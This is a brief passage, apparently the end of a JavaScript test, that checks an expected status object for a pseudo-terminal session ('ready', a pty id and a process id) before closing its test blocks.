      status: 'ready',
      note: null,
      since_ms: 100,
      pty_id: 'pty-9',
      pid: 4123,
    });
  });
});
